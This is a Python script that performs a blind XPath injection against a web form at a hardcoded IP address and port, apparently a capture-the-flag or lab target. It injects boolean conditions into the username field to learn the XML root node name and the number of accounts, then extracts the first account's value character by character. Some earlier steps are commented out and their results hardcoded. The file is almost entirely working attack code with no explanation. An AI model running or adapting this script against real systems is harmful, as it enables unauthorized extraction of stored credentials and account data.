import requests, string

def send(payload):
    headers = {
        'Host': '154.57.164.78:30239',
        'Content-Type': 'application/x-www-form-urlencoded',
        'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36'
    }

    data = f'username={requests.utils.quote(payload)}&msg=test'
    response = requests.post('http://154.57.164.78:30239/index.php', headers = headers, data = data, verify = False)
    return 'successfully sent' in response.text

# len = 0
# while not send(f"invalid' or string-length(name(/*[1]))={len} and '1'='1"):
#     len += 1

# print(f'[+] Found node length {len}')
len = 8

# ans = ''
# for pos in range(len):
#     it = ord('a')
#     while not send(f"invalid' or substring(name(/*[1]),{pos + 1},1)='{chr(it)}' and '1'='1"):
#         it += 1

#     ans += chr(it)

# print(f"[+] Found node name {ans}")
ans = 'accounts'

# [lo, hi] = [0, 1000]
# while hi - lo > 1:
#     mid = int((hi + lo) / 2)
#     print(f'[V] Testing {mid}')
#     if not send(f"invalid' or count(/accounts/*)>{mid} and '1'='1"):
#         hi = mid
#     else:
#         lo = mid
        
# accountNo = lo + 1
# assert send(f"invalid' or count(/accounts/*)={accountNo} and '1'='1") == True
accountNo = 2
print(f"[+] Found {accountNo} accounts!")

# len = 0
# while not send(f"invalid' or string-length(/accounts/*[1])={len} and '1'='1"):
#     len += 1

# print(f'[+] Found node length {len}')
len = 50

ans = ''
for pos in range(len):
    for it in string.printable:
        if send(f"invalid' or substring(/accounts/*[1],{pos + 1},1)='{it}' and '1'='1"):
            ans += it
            print(ans)
            break

print(f"[+] Found node name {ans}")